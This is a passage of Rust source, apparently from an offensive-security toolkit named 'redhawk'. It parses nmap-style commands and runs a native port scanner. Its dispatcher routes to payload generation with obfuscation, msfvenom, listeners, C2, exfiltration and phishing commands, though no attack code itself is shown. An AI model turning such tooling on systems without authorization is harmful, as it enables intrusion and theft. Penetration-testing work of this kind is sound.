//! One nmap-style command grammar, shared by the binary and the console.
//!
//! `redhawk <command> [options] <target...>` with nmap's option spelling:
//! single-dash switches (`-sV`, `-Pn`), values glued or separate
//! (`-p22,80`, `-p 22,80`, `-p-`, `-T4`). Every option also has a `--long`
//! alias. A bare target defaults to the native port scan; any nmap engine
//! switch switches the default to the nmap-backed scan.

use crate::{c2, exfil, nmap, payload, portscan, recon, services, store, tls, webscan};
use anyhow::{anyhow, bail, Context, Result};
use serde::Serialize;
use std::io::{IsTerminal, Write as _};
use std::time::Duration;

/// Options accepted alongside any command.
#[derive(Debug, Default)]
pub struct Opts {
    pub json: bool,
    pub decrypt: bool,
    pub output: Option<String>,
    pub ports: Option<String>,
    pub top: Option<usize>,
    pub timing: Option<u8>,
    pub threads: Option<usize>,
    pub timeout_ms: Option<u64>,
    pub nmap_args: Vec<String>,
    pub profile: Option<String>,
    pub dirs: Option<String>,
    pub lhost: Option<String>,
    pub lport: Option<u16>,
    pub payload: Option<String>,
    pub format: Option<String>,
    pub token: Option<String>,
    pub obfuscate: Option<String>,
    pub exitfunc: Option<String>,
    pub cmd: Option<String>,
    pub tag: Option<String>,
    pub shell: Option<String>,
    pub argv0: Option<String>,
    pub rhost: Option<String>,
    pub ahost: Option<String>,
    pub cport: Option<u16>,
    pub scopeid: Option<u32>,
    pub shellpath: Option<String>,
    pub dll: Option<String>,
    pub list_payloads: bool,
    pub ct: bool,
    pub encoder: Option<String>,
    /// Positional arguments: targets, or the trailing fields of `payload`.
    pub args: Vec<String>,
}

/// Value-less switches passed straight to nmap. `-sT` and `-Pn` also work on
/// the native scanner, where they are no-ops (it is always a connect scan).
const NMAP_SWITCHES: &[(&str, &str)] = &[
    ("sT", "-sT"),
    ("sS", "-sS"),
    ("sV", "-sV"),
    ("sU", "-sU"),
    ("sC", "-sC"),
    ("A", "-A"),
    ("O", "-O"),
    ("Pn", "-Pn"),
    ("sn", "-sn"),
    ("n", "-n"),
    ("f", "-f"),
];

/// Timing templates: thread count and connect timeout.
fn threads_for(t: Option<u8>) -> usize {
    match t.unwrap_or(4) {
        0 => 8,
        1 => 16,
        2 => 64,
        3 => 256,
        5 => 2048,
        _ => 1024,
    }
}

fn timeout_ms_for(t: Option<u8>) -> u64 {
    match t.unwrap_or(4) {
        0 => 3000,
        1 => 2000,
        2 => 1000,
        3 => 500,
        5 => 150,
        _ => 400,
    }
}

pub fn canonical(name: &str) -> &str {
    match name {
        "portscan" | "ps" | "sT" => "ports",
        "nmap" => "scan",
        "whois" => "recon",
        "nikto" => "web",
        "shell" => "payload",
        "svc" => "services",
        "cert" => "tls",
        "crt" => "ct",
        "exit" | "q" => "quit",
        "?" => "help",
        other => other,
    }
}

/// Split `redhawk <command> ...` into a canonical command and its arguments.
/// An explicit command word wins; otherwise a bare target defaults to the
/// native `ports` scanner, and any nmap engine switch makes it `scan`.
pub fn route(tokens: &[String]) -> (&'static str, &[String]) {
    let Some(first) = tokens.first() else {
        return ("", &[]);
    };
    if !first.starts_with('-') {
        let cmd = canonical(first);
        if let Some(fixed) = fixed_command(cmd) {
            return (fixed, &tokens[1..]);
        }
    }
    if engine(tokens) {
        ("scan", tokens)
    } else {
        ("ports", tokens)
    }
}

fn fixed_command(name: &str) -> Option<&'static str> {
    Some(match name {
        "ports" => "ports",
        "scan" => "scan",
        "recon" => "recon",
        "web" => "web",
        "tls" => "tls",
        "ct" => "ct",
        "payload" => "payload",
        "msfvenom" => "msfvenom",
        "listener" => "listener",
        "handler" => "handler",
        "exfil" => "exfil",
        "services" => "services",
        "profiles" => "profiles",
        "c2" => "c2",
        "completions" => "completions",
        "config" => "config",
        "run" => "run",
        "help" => "help",
        "banner" => "banner",
        "version" => "version",
        "clear" => "clear",
        "quit" => "quit",
        "phish" => "phish",
        _ => return None,
    })
}

/// True when the line asks for something only nmap can do. `-sT` and `-Pn`
/// describe what the native connect scanner already does, so they do not
/// promote the line to the nmap engine.
fn engine(tokens: &[String]) -> bool {
    const LONG: &[&str] = &[
        "script",
        "profile",
        "args",
        "syn",
        "connect",
        "service",
        "udp",
        "scripts",
        "aggressive",
        "os",
        "discovery",
        "fragment",
        "no-dns",
        "no-ping",
    ];
    tokens
        .iter()
        .filter(|arg| arg.starts_with('-'))
        .any(|arg| {
            let flag = arg.trim_start_matches('-');
            let flag = flag.split('=').next().unwrap_or(flag);
            LONG.contains(&flag)
                || NMAP_SWITCHES
                    .iter()
                    .any(|(k, _)| *k == flag && *k != "sT" && *k != "Pn")
        })
}

const COMMANDS: &[&str] = &[
    "ports", "scan", "recon", "web", "tls", "ct", "payload", "msfvenom", "listener", "handler",
    "exfil", "services", "profiles", "c2", "run", "config", "completions", "phish", "help",
    "banner", "version", "clear", "quit",
];
const LONG_OPTIONS: &[&str] = &[
    "ports", "top", "top-ports", "timing", "threads", "timeout", "output", "dirs", "lhost",
    "host", "lport", "port", "payload", "format", "token", "obfuscate", "profile", "script",
    "args", "exitfunc", "cmd", "tag", "shell", "argv0", "rhost", "ahost", "cport", "scopeid",
    "shellpath", "dll", "json", "decrypt", "list", "no-ping", "syn", "connect", "service",
    "udp", "scripts", "aggressive", "os", "discovery", "fragment", "no-dns", "ct", "encoder",
];
const SHORT_OPTIONS: &[&str] = &[
    "p", "P", "l", "T", "t", "w", "o", "r", "F", "k", "L", "j", "d", "e",
];

fn edit_distance(a: &str, b: &str) -> usize {
    let a: Vec<char> = a.chars().collect();
    let b: Vec<char> = b.chars().collect();
    let mut prev: Vec<usize> = (0..=b.len()).collect();
    for (i, ca) in a.iter().enumerate() {
        let mut cur = vec![i + 1; b.len() + 1];
        for (j, cb) in b.iter().enumerate() {
            cur[j + 1] = ((prev[j] + usize::from(ca != cb)).min(prev[j + 1] + 1)).min(cur[j] + 1);
        }
        prev = cur;
    }
    prev[b.len()]
}

fn suggest<'a>(input: &str, names: &[&'a str]) -> Option<&'a str> {
    let max = if input.len() <= 3 { 1 } else { 2 };
    names
        .iter()
        .map(|n| (edit_distance(input, n), *n))
        .filter(|(d, n)| *d <= max && *n != input)
        .min_by_key(|(d, _)| *d)
        .map(|(_, n)| n)
}

fn unknown_option(flag: &str) -> anyhow::Error {
    let long = flag.starts_with("--");
    let name = flag.trim_start_matches('-');
    let hint = suggest(name, if long { LONG_OPTIONS } else { SHORT_OPTIONS })
        .map(|s| format!(" (did you mean `{}{s}`?)", if long { "--" } else { "-" }))
        .unwrap_or_default();
    anyhow!("unknown option {flag}{hint}; run `redhawk help` for valid options")
}

fn number<T: std::str::FromStr>(value: &str, flag: &str) -> Result<T> {
    value
        .parse()
        .map_err(|_| anyhow!("{flag} expects a number, got {value:?}"))
}

fn usage_hint(command: &str) -> &'static str {
    match command {
        "ports" => "usage: redhawk ports [options] <target...>   (-p <spec> | --top N)",
        "scan" => "usage: redhawk scan [options] <target...>   (-sV -sC -p 1-1024 -T4)",
        "recon" => "usage: redhawk recon [--ct] <domain|ip>",
        "web" => "usage: redhawk web [options] <url>   (-r wordlist)",
        "tls" => "usage: redhawk tls <host[:port]>",
        "ct" => "usage: redhawk ct <domain>",
        "completions" => "usage: redhawk completions <bash|zsh|fish|powershell>",
        "config" => "usage: redhawk config [<key> <value>]",
        "run" => "usage: redhawk run <file.rh>",
        "payload" => "usage: redhawk payload <kind> -l <lhost> -P <lport> [-o file] [--obfuscate base64|reverse]",
        "msfvenom" => "usage: redhawk msfvenom [-l <lhost>] [-P <lport>] [-p payload] [-F format] [-o <file>] [payload options]   (use -L to list payloads)",
        "listener" => "usage: redhawk listener -l <lhost> -P <lport> [-p payload] [-o file.rc]",
        "handler" => "usage: redhawk handler -l <lhost> -P <lport>",
        "exfil" => "usage: redhawk exfil <dir|archive> [-d] [-o file]",
        "services" => "usage: redhawk services <port|name>",
        _ => "run `redhawk help` for commands and options",
    }
}

pub fn parse(command: &str, tokens: &[String]) -> Result<Opts> {
    // `-p` is nmap's port spec everywhere except the Metasploit helpers,
    // where it keeps msfvenom's meaning: payload name.
    let payload_p = matches!(command, "payload" | "msfvenom" | "listener" | "handler");
    let mut o = Opts::default();
    let mut literal = false;
    let mut i = 0;

    while i < tokens.len() {
        let token = tokens[i].clone();
        i += 1;

        if literal || token == "-" || !token.starts_with('-') {
            o.args.push(token);
            continue;
        }
        if token == "--" {
            literal = true;
            continue;
        }

        if let Some(long) = token.strip_prefix("--") {
            let (name, inline) = match long.split_once('=') {
                Some((n, v)) => (n, Some(v.to_string())),
                None => (long, None),
            };
            let takes_value = matches!(
                name,
                "ports"
                    | "top"
                    | "top-ports"
                    | "timing"
                    | "threads"
                    | "timeout"
                    | "output"
                    | "dirs"
                    | "lhost"
                    | "host"
                    | "lport"
                    | "port"
                    | "payload"
                    | "format"
                    | "token"
                    | "obfuscate"
                    | "profile"
                    | "script"
                    | "args"
                    | "exitfunc"
                    | "cmd"
                    | "tag"
                    | "shell"
                    | "argv0"
                    | "rhost"
                    | "ahost"
                    | "cport"
                    | "scopeid"
                    | "shellpath"
                    | "dll"
                    | "encoder"
            );
            if inline.is_some() && !takes_value {
                bail!("--{name} takes no value (got `{token}`)");
            }
            let mut value = |what: &str| -> Result<String> {
                if let Some(v) = inline.clone() {
                    return Ok(v);
                }
                if i < tokens.len() {
                    let v = tokens[i].clone();
                    i += 1;
                    Ok(v)
                } else {
                    bail!("--{what} needs a value ({})", usage_hint(command))
                }
            };
            match name {
                "json" => o.json = true,
                "decrypt" => o.decrypt = true,
                "list" => o.list_payloads = true,
                "ct" => o.ct = true,
                "ports" => o.ports = Some(value("ports")?),
                "top" | "top-ports" => o.top = Some(number(&value("top")?, "--top")?),
                "timing" => {
                    let timing: u8 = number(&value("timing")?, "--timing")?;
                    if timing > 5 {
                        bail!("--timing must be 0-5 (got {timing})");
                    }
                    o.timing = Some(timing);
                }
                "threads" => o.threads = Some(number(&value("threads")?, "--threads")?),
                "timeout" => o.timeout_ms = Some(number(&value("timeout")?, "--timeout")?),
                "output" => o.output = Some(value("output")?),
                "dirs" => o.dirs = Some(value("dirs")?),
                "lhost" | "host" => o.lhost = Some(value("lhost")?),
                "lport" | "port" => o.lport = Some(number(&value("lport")?, "--lport")?),
                "payload" => o.payload = Some(value("payload")?),
                "format" => o.format = Some(value("format")?),
                "token" => o.token = Some(value("token")?),
                "obfuscate" => o.obfuscate = Some(value("obfuscate")?),
                "profile" => o.profile = Some(value("profile")?),
                "exitfunc" => o.exitfunc = Some(value("exitfunc")?),
                "cmd" => o.cmd = Some(value("cmd")?),
                "tag" => o.tag = Some(value("tag")?),
                "shell" => o.shell = Some(value("shell")?),
                "argv0" => o.argv0 = Some(value("argv0")?),
                "rhost" => o.rhost = Some(value("rhost")?),
                "ahost" => o.ahost = Some(value("ahost")?),
                "cport" => o.cport = Some(number(&value("cport")?, "--cport")?),
                "scopeid" => o.scopeid = Some(number(&value("scopeid")?, "--scopeid")?),
                "shellpath" => o.shellpath = Some(value("shellpath")?),
                "dll" => o.dll = Some(value("dll")?),
                "encoder" => o.encoder = Some(value("encoder")?),
                "script" => {
                    o.nmap_args.push("--script".to_string());
                    o.nmap_args.push(value("script")?);
                }
                "args" => o
                    .nmap_args
                    .extend(value("args")?.split_whitespace().map(str::to_string)),
                "no-ping" => o.nmap_args.push("-Pn".to_string()),
                "syn" | "connect" | "service" | "udp" | "scripts" | "aggressive" | "os"
                | "discovery" | "fragment" | "no-dns" => {
                    let short = match name {
                        "syn" => "sS",
                        "connect" => "sT",
                        "service" => "sV",
                        "udp" => "sU",
                        "scripts" => "sC",
                        "aggressive" => "A",
                        "os" => "O",
                        "discovery" => "sn",
                        "fragment" => "f",
                        _ => "n",
                    };
                    o.nmap_args.push(format!("-{short}"));
                }
                other => return Err(unknown_option(&format!("--{other}"))),
            }
            continue;
        }

        let body = &token[1..];
        if let Some((_, flag)) = NMAP_SWITCHES.iter().find(|(k, _)| *k == body) {
            o.nmap_args.push((*flag).to_string());
            continue;
        }
        if body.chars().all(|c| c == 'j' || c == 'd') {
            for c in body.chars() {
                if c == 'j' {
                    o.json = true;
                } else {
                    o.decrypt = true;
                }
            }
            continue;
        }

        let mut chars = body.chars();
        let key = chars.next().ok_or_else(|| anyhow!("empty option"))?;
        let glued: String = chars.collect();
        let mut value = |what: char| -> Result<String> {
            if !glued.is_empty() {
                return Ok(glued.clone());
            }
            if i < tokens.len() {
                let v = tokens[i].clone();
                i += 1;
                Ok(v)
            } else {
                bail!("-{what} needs a value ({})", usage_hint(command))
            }
        };
        match key {
            'p' => {
                let v = value('p')?;
                if payload_p {
                    o.payload = Some(v);
                } else {
                    o.ports = Some(v);
                }
            }
            'P' => o.lport = Some(number(&value('P')?, "-P")?),
            'l' => o.lhost = Some(value('l')?),
            'T' => {
                let timing: u8 = number(&value('T')?, "-T")?;
                if timing > 5 {
                    bail!("-T must be 0-5 (got {timing})");
                }
                o.timing = Some(timing);
            }
            't' => o.threads = Some(number(&value('t')?, "-t")?),
            'w' => o.timeout_ms = Some(number(&value('w')?, "-w")?),
            'o' => o.output = Some(value('o')?),
            'r' => o.dirs = Some(value('r')?),
            'F' => o.format = Some(value('F')?),
            'e' => o.encoder = Some(value('e')?),
            'k' => o.token = Some(value('k')?),
            'L' => {
                if !glued.is_empty() {
                    bail!("-L takes no value (got `{token}`)");
                }
                o.list_payloads = true;
            }
            'j' | 'd' => {
                if !glued.is_empty() {
                    bail!("-{key} takes no value (got `{token}`)");
                }
                if key == 'j' {
                    o.json = true;
                } else {
                    o.decrypt = true;
                }
            }
            other => return Err(unknown_option(&format!("-{other}"))),
        }
    }

    Ok(o)
}

pub fn dispatch(tokens: &[String]) -> Result<String> {
    let (command, rest) = route(tokens);
    let mut opts = parse(command, rest)?;
    check_options(command, &opts)?;
    apply_config(command, &mut opts)?;
    if command == "ports" {
        if let Some(first) = opts.args.first() {
            if !first.contains(['.', ':', '/', '\\']) && !first.eq_ignore_ascii_case("localhost") {
                if let Some(s) = suggest(&first.to_ascii_lowercase(), COMMANDS) {
                    bail!(
                        "unknown command: {first}; did you mean `{s}`? run `redhawk help` for commands"
                    );
                }
            }
        }
    }
    if matches!(command, "ports" | "scan") {
        if let Some(word) = opts
            .args
            .iter()
            .find(|a| fixed_command(canonical(a)).is_some())
        {
            bail!("{word:?} looks like a command; options follow the command: redhawk {word} <target>");
        }
    }

    match command {
        "help" => Ok(HELP.to_string()),
        "banner" => Ok(banner()),
        "version" => Ok(format!("redhawk {}", env!("CARGO_PKG_VERSION"))),
        "quit" | "clear" => Ok(String::new()),
        "profiles" => {
            if opts.json {
                return as_json(&nmap::profiles());
            }
            let mut out = String::new();
            for p in nmap::profiles() {
                out.push_str(&format!("{:<12} {:<36} {}\n", p.id, p.args, p.description));
            }
            Ok(out.trim_end().to_string())
        }
        "services" => {
            let query = if !opts.args.is_empty() {
                opts.args.join(" ")
            } else {
                opts.ports.clone().unwrap_or_default()
            };
            if query.trim().is_empty() {
                bail!("usage: redhawk services <port|name>");
            }
            let found = services::lookup(&query);
            if opts.json {
                as_json(&found)
            } else {
                Ok(services::format(&found).trim_end().to_string())
            }
        }
        "ports" => ports(&opts),
        "scan" => scan(&opts),
        "recon" => recon(&opts),
        "web" => web(&opts),
        "tls" => tls_cmd(&opts),
        "ct" => ct_cmd(&opts),
        "payload" => payload_cmd(&mut opts),
        "msfvenom" => msfvenom(&mut opts),
        "listener" => listener(&mut opts),
        "handler" => handler(&mut opts),
        "exfil" => exfil_cmd(&opts),
        "c2" => c2_cmd(&opts),
        "completions" => completions(&opts),
        "config" => config_cmd(&opts),
        "run" => run_script(&opts),
        "phish" => bail!("phish is handled by the top-level CLI/console, not as a script command"),
        other => {
            let hint = suggest(&other.to_ascii_lowercase(), COMMANDS)
                .map(|s| format!("; did you mean `{s}`?"))
                .unwrap_or_default();
            bail!("unknown command: {other}{hint} run `redhawk help` for commands")
        }
    }
}

/// Reject options a command never reads. Silent ignores hide typos and, worse,
/// make the wrong scan look authoritative.
fn check_options(command: &str, o: &Opts) -> Result<()> {
    if matches!(command, "help" | "banner" | "version" | "quit" | "clear") {
        return Ok(());
    }
    let host_cmd = matches!(command, "payload" | "msfvenom" | "listener" | "handler" | "c2");
    let scan_cmd = matches!(command, "ports" | "scan");
    let json_cmd = matches!(
        command,
        "ports" | "scan" | "recon" | "web" | "tls" | "ct" | "services" | "profiles"
            | "payload" | "msfvenom" | "listener" | "exfil" | "config"
    );
    let mut bad: Vec<&str> = Vec::new();
    if o.ports.is_some() && !scan_cmd {
        bad.push("-p");
    }
    if o.top.is_some() && !scan_cmd {
        bad.push("--top");
    }
    if o.timing.is_some() && !scan_cmd {
        bad.push("-T");
    }
    if o.threads.is_some() && !matches!(command, "ports" | "web") {
        bad.push("-t");
    }
    if o.timeout_ms.is_some() && command != "ports" {
        bad.push("-w");
    }
    if o.dirs.is_some() && command != "web" {
        bad.push("-r");
    }
    if o.lhost.is_some() && !host_cmd {
        bad.push("-l");
    }
    if o.lport.is_some() && !host_cmd {
        bad.push("-P");
    }
    if o.payload.is_some() && !matches!(command, "payload" | "msfvenom" | "listener" | "handler") {
        bad.push("-p/--payload");
    }
    if o.format.is_some() && command != "msfvenom" {
        bad.push("-F");
    }
    if o.encoder.is_some() && command != "msfvenom" {
        bad.push("-e/--encoder");
    }
    if o.ct && command != "recon" {
        bad.push("--ct");
    }
    if o.token.is_some() && command != "c2" {
        bad.push("-k");
    }
    if o.obfuscate.is_some() && command != "payload" {
        bad.push("--obfuscate");
    }
    if o.profile.is_some() && command != "scan" {
        bad.push("--profile");
    }
    if o.decrypt && command != "exfil" {
        bad.push("-d");
    }
    if command != "msfvenom" {
        for (set, label) in [
            (o.exitfunc.is_some(), "--exitfunc"),
            (o.cmd.is_some(), "--cmd"),
            (o.tag.is_some(), "--tag"),
            (o.shell.is_some(), "--shell"),
            (o.argv0.is_some(), "--argv0"),
            (o.rhost.is_some(), "--rhost"),
            (o.ahost.is_some(), "--ahost"),
            (o.cport.is_some(), "--cport"),
            (o.scopeid.is_some(), "--scopeid"),
            (o.shellpath.is_some(), "--shellpath"),
            (o.dll.is_some(), "--dll"),
            (o.list_payloads, "-L"),
        ] {
            if set {
                bad.push(label);
            }
        }
    }
    let output_cmd = matches!(
        command,
        "ports" | "scan" | "recon" | "web" | "tls" | "ct" | "payload" | "msfvenom"
            | "listener" | "exfil"
    );
    if o.output.is_some() && !output_cmd {
        bad.push("-o");
    }
    if o.json && !json_cmd {
        bad.push("-j");
    }
    for a in &o.nmap_args {
        // The native scanner is always a connect scan with discovery off.
        if command != "scan" && a != "-sT" && a != "-Pn" {
            bad.push(a.as_str());
        }
    }
    if let Some(first) = bad.first() {
        bail!("{command} does not take {first}; run `redhawk help` for valid options");
    }
    Ok(())
}

fn emit(opts: &Opts, text: String) -> Result<String> {
    match &opts.output {
        Some(path) => {
            std::fs::write(path, &text).with_context(|| format!("write {path}"))?;
            Ok(format!("wrote {path}"))
        }
        None => Ok(text),
    }
}

fn as_json<T: Serialize>(value: &T) -> Result<String> {
    Ok(serde_json::to_string_pretty(value)?)
}

const CONFIG_KEYS: &[&str] = &["threads", "timeout", "timing", "top"];

fn validate_config_value(key: &str, value: &str) -> Result<()> {
    match key {
        "threads" => {
            let n: usize = value.parse().map_err(|_| anyhow!("threads must be 1-4096"))?;
            if !(1..=4096).contains(&n) {
                bail!("threads must be 1-4096");
            }
        }
        "timeout" => {
            let n: u64 = value.parse().map_err(|_| anyhow!("timeout must be milliseconds >= 50"))?;
            if n < 50 {
                bail!("timeout must be >= 50 ms");
            }
        }
        "timing" => {
            let n: u8 = value.parse().map_err(|_| anyhow!("timing must be 0-5"))?;
            if n > 5 {
                bail!("timing must be 0-5");
            }
        }
        "top" => {
            let n: usize = value.parse().map_err(|_| anyhow!("top must be 1-65535"))?;
            if n == 0 || n > 65535 {
                bail!("top must be 1-65535");
            }
        }
        other => bail!("unknown config key {other:?}; valid keys: {}", CONFIG_KEYS.join(", ")),
    }
    Ok(())
}

/// Fill unset options from `config`. Only options the command accepts are
/// applied, and explicit flags always win.
fn apply_config(command: &str, opts: &mut Opts) -> Result<()> {
    if !matches!(command, "ports" | "scan" | "web") {
        return Ok(());
    }
    for (key, value) in store::load_config()? {
        if let Err(e) = validate_config_value(&key, &value) {
            eprintln!("[!] ignoring config {key}: {e}");
            continue;
        }
        match key.as_str() {
            "threads" if matches!(command, "ports" | "web") && opts.threads.is_none() => {
                opts.threads = Some(value.parse()?);
            }
            "timeout" if command == "ports" && opts.timeout_ms.is_none() => {
                opts.timeout_ms = Some(value.parse()?);
            }
            "timing" if matches!(command, "ports" | "scan") && opts.timing.is_none() => {
                opts.timing = Some(value.parse()?);
            }
            "top" if matches!(command, "ports" | "scan") && opts.top.is_none() => {
                opts.top = Some(value.parse()?);
            }
            _ => {}
        }
    }
    Ok(())
}

fn config_cmd(opts: &Opts) -> Result<String> {
    let path = store::config_path()?;
    match opts.args.as_slice() {
        [] => {
            let entries = store::load_config()?;
            if opts.json {
                let map: std::collections::BTreeMap<String, String> = entries.into_iter().collect();
                return as_json(&map);
            }
            if entries.is_empty() {
                return Ok(format!("no config set ({})", path.display()));
            }
            let mut out = String::new();
            for (k, v) in entries {
                out.push_str(&format!("{k}={v}\n"));
            }
            out.push_str(&format!("# {}", path.display()));
            Ok(out)
        }
        [key] => {
            let entries = store::load_config()?;
            let value = entries
                .into_iter()
                .find(|(k, _)| k == key)
                .map(|(_, v)| v)
                .ok_or_else(|| anyhow!("config key {key:?} is not set"))?;
            if opts.json {
                return as_json(&serde_json::json!({ "key": key, "value": value }));
            }
            Ok(format!("{key}={value}"))
        }
        [key, value] => {
            validate_config_value(key, value)?;
            store::set_config(key, value)?;
            if opts.json {
                return as_json(&serde_json::json!({ "key": key, "value": value, "path": path }));
            }
            Ok(format!("{key}={value} (written to {})", path.display()))
        }
        _ => bail!("usage: redhawk config [<key> <value>]"),
    }
}

fn completions(opts: &Opts) -> Result<String> {
    let shell = opts
        .args
        .first()
        .ok_or_else(|| anyhow!("usage: redhawk completions <bash|zsh|fish|powershell>"))?
        .to_ascii_lowercase();
    if opts.args.len() > 1 {
        bail!("completions takes one shell name");
    }
    let cmds = COMMANDS.join(" ");
    let opts_dash: Vec<String> = SHORT_OPTIONS
        .iter()
        .map(|o| format!("-{o}"))
        .chain(LONG_OPTIONS.iter().map(|o| format!("--{o}")))
        .collect();
    let opts_list = opts_dash.join(" ");
    let script = match shell.as_str() {
        "bash" => format!(
            "_redhawk() {{\n    local cur=\"${{COMP_WORDS[COMP_CWORD]}}\"\n    if [[ \"$cur\" == -* ]]; then\n        COMPREPLY=( $(compgen -W \"{opts_list}\" -- \"$cur\") )\n    else\n        COMPREPLY=( $(compgen -W \"{cmds}\" -- \"$cur\") )\n    fi\n}}\ncomplete -F _redhawk redhawk"
        ),
        "zsh" => format!(
            "#compdef redhawk\n_redhawk() {{\n    local -a cmds opts\n    cmds=({cmds})\n    opts=({opts_list})\n    _describe -t commands 'command' cmds\n    _describe -t options 'option' opts\n}}\ncompdef _redhawk redhawk"
        ),
        "fish" => format!(
            "complete -c redhawk -f -n '__fish_use_subcommand' -a '{cmds}'\ncomplete -c redhawk -f -a '{opts_list}'"
        ),
        "powershell" | "pwsh" => {
            let mut words: Vec<String> = COMMANDS.iter().map(|w| format!("'{w}'")).collect();
            words.extend(SHORT_OPTIONS.iter().map(|w| format!("'-{w}'")));
            words.extend(LONG_OPTIONS.iter().map(|w| format!("'--{w}'")));
            format!(
                "Register-ArgumentCompleter -Native -CommandName redhawk -ScriptBlock {{\n    param($wordToComplete, $commandAst, $cursorPosition)\n    $words = @({})\n    $words | Where-Object {{ $_ -like \"$wordToComplete*\" }} | ForEach-Object {{\n        [System.Management.Automation.CompletionResult]::new($_, $_, 'ParameterValue', $_)\n    }}\n}}",
                words.join(",")
            )
        }
        other => bail!("unsupported shell {other:?}; supported: bash, zsh, fish, powershell"),
    };
    Ok(script)
}

fn run_script(opts: &Opts) -> Result<String> {
    let path = opts
        .args
        .first()
        .ok_or_else(|| anyhow!("usage: redhawk run <file.rh>"))?;
    if opts.args.len() > 1 {
        bail!("run takes one script file");
    }
    let text = std::fs::read_to_string(path).with_context(|| format!("read {path}"))?;
    let mut out = String::new();
    for (i, raw) in text.lines().enumerate() {
        let line = strip_comment(raw).trim();
        if line.is_empty() {
            continue;
        }
        let tokens = split(line).with_context(|| format!("{path}:{}", i + 1))?;
        if tokens.is_empty() {
            continue;
        }
        let cmd = canonical(tokens[0].as_str());
        if matches!(cmd, "run" | "quit" | "clear" | "phish" | "handler") {
            bail!("{path}:{}: `{cmd}` is not allowed inside a script", i + 1);
        }
        let chunk = dispatch(&tokens).map_err(|e| anyhow!("{path}:{}: {e:#}", i + 1))?;
        if !chunk.is_empty() {
            if !out.is_empty() && !out.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&chunk);
            if !out.ends_with('\n') {
                out.push('\n');
            }
        }
    }
    store::append_history("run", path, &format!("{} lines", text.lines().count()));
    Ok(out.trim_end().to_string())
}

fn ports(opts: &Opts) -> Result<String> {
    if opts.args.is_empty() {
        bail!("usage: redhawk ports [options] <target...>   (-p <spec> | --top N)");
    }
    let selected: Vec<u16> = match opts.ports.as_deref() {
        Some("-") | Some("all") => (1..=65535).collect(),
        Some(spec) => portscan::parse_ports(spec)?,
        None => {
            let top = opts.top.unwrap_or(1000);
            if top == 0 || top > 65535 {
                bail!("--top must be 1-65535");
            }
            services::top_ports(top, "tcp")
        }
    };
    if selected.is_empty() {
        bail!("no ports selected");
    }
    let threads = opts.threads.unwrap_or_else(|| threads_for(opts.timing)).max(1);
    let timeout = Duration::from_millis(opts.timeout_ms.unwrap_or_else(|| timeout_ms_for(opts.timing)).max(50));

    // Targets run side by side, sharing the thread budget so N targets do not
    // multiply the concurrency or the runtime.
    let per_target = (threads / opts.args.len()).max(1);
    let single_progress = opts.args.len() == 1 && std::io::stderr().is_terminal() && !opts.json;
    let progress_state = std::sync::Mutex::new(std::time::Instant::now());
    let progress_cb = |done: usize, total: usize| {
        let mut last = progress_state.lock().unwrap_or_else(|e| e.into_inner());
        if done == total || last.elapsed() >= Duration::from_millis(200) {
            eprint!("\r\x1b[2K[ports] {done}/{total} checked");
            let _ = std::io::stderr().flush();
            *last = std::time::Instant::now();
        }
    };
    let progress: Option<&(dyn Fn(usize, usize) + Sync)> =
        if single_progress { Some(&progress_cb) } else { None };
    let results: Vec<Result<portscan::ScanReport>> = std::thread::scope(|s| {
        let handles: Vec<_> = opts
            .args
            .iter()
            .map(|target| {
                let selected = &selected;
                s.spawn(move || {
                    portscan::scan(target, selected, per_target, timeout, progress)
                })
            })
            .collect();
        handles
            .into_iter()
            .map(|h| h.join().unwrap_or_else(|_| Err(anyhow!("scanner thread panicked"))))
            .collect()
    });
    if single_progress {
        eprintln!();
    }
    let mut reports = Vec::new();
    let mut failures: Vec<String> = Vec::new();
    for (target, result) in opts.args.iter().zip(results) {
        match result {
            Ok(report) => reports.push(report),
            Err(e) => failures.push(format!("{target}: {e:#}")),
        }
    }
    if reports.is_empty() {
        bail!("{}", failures.join("\n"));
    }
    if opts.json && !failures.is_empty() {
        bail!("some targets failed, refusing partial JSON:\n{}", failures.join("\n"));
    }
    store::append_history(
        "ports",
        &opts.args.join(","),
        &format!("{} ports, {} open", selected.len(), reports.iter().map(|r| r.open.len()).sum::<usize>()),
    );
    let mut text = if opts.json {
        if reports.len() == 1 {
            as_json(&reports[0])?
        } else {
            as_json(&reports)?
        }
    } else {
        reports.iter().map(portscan::format).collect()
    };
    for failure in &failures {
        text.push_str(&format!("failed: {failure}\n"));
    }
    emit(opts, text)
}

/// Remove `name` and its following value (or a glued `nameVALUE`) from args.
fn strip_option(args: &mut Vec<String>, names: &[&str]) {
    let mut i = 0;
    while i < args.len() {
        let a = &args[i];
        if names.iter().any(|n| a == n) {
            args.remove(i);
            if i < args.len() {
                args.remove(i);
            }
        } else if names.iter().any(|n| a.starts_with(n) && a.len() > n.len()) {
            args.remove(i);
        } else {
            i += 1;
        }
    }
}

fn scan(opts: &Opts) -> Result<String> {
    if opts.args.is_empty() {
        bail!("usage: redhawk scan [options] <target...>   (-sV -sC -p 1-1024 -T4)");
    }
    let mut args: Vec<String> = match &opts.profile {
        Some(id) => {
            let profile = nmap::profile(id)
                .ok_or_else(|| anyhow!("unknown profile: {id} (try `redhawk profiles`)"))?;
            nmap::effective_args(&profile)
                .split_whitespace()
                .map(str::to_string)
                .collect()
        }
        None => Vec::new(),
    };
    args.extend(opts.nmap_args.iter().cloned());
    if cfg!(windows) {
        // Raw-socket scans and fragmentation cannot work without Npcap.
        args.retain(|a| a != "-f");
    }
    if let Some(spec) = &opts.ports {
        strip_option(&mut args, &["--top-ports", "-p"]);
        args.push("-p".to_string());
        args.push(if spec == "all" { "-".to_string() } else { spec.clone() });
    }
    if let Some(t) = opts.timing {
        strip_option(&mut args, &["-T"]);
        args.push(format!("-T{t}"));
    }
    let top = opts.top.unwrap_or(1000);
    if top == 0 || top > 65535 {
        bail!("--top must be 1-65535");
    }
    const TYPES: &[&str] = &["-sS", "-sT", "-sU", "-sn", "-sA", "-A"];
    if !args.iter().any(|a| TYPES.contains(&a.as_str())) {
        args.push(if cfg!(windows) { "-sT" } else { "-sS" }.to_string());
    }
    if !args.iter().any(|a| a.starts_with("-T")) {
        args.push("-T4".to_string());
    }
    let has_ports = args
        .iter()
        .any(|a| a == "-p" || a.starts_with("-p") || a == "--top-ports");
    if !has_ports && !args.iter().any(|a| a == "-sn") {
        args.push("--top-ports".to_string());
        args.push(top.to_string());
    }

    let base = nmap::Profile {
        id: "custom",
        args: "",
        description: "",
    };
    let xml = nmap::run_many(&opts.args, &base, &args, None)?;
    let results = nmap::parse_all(&xml)?;
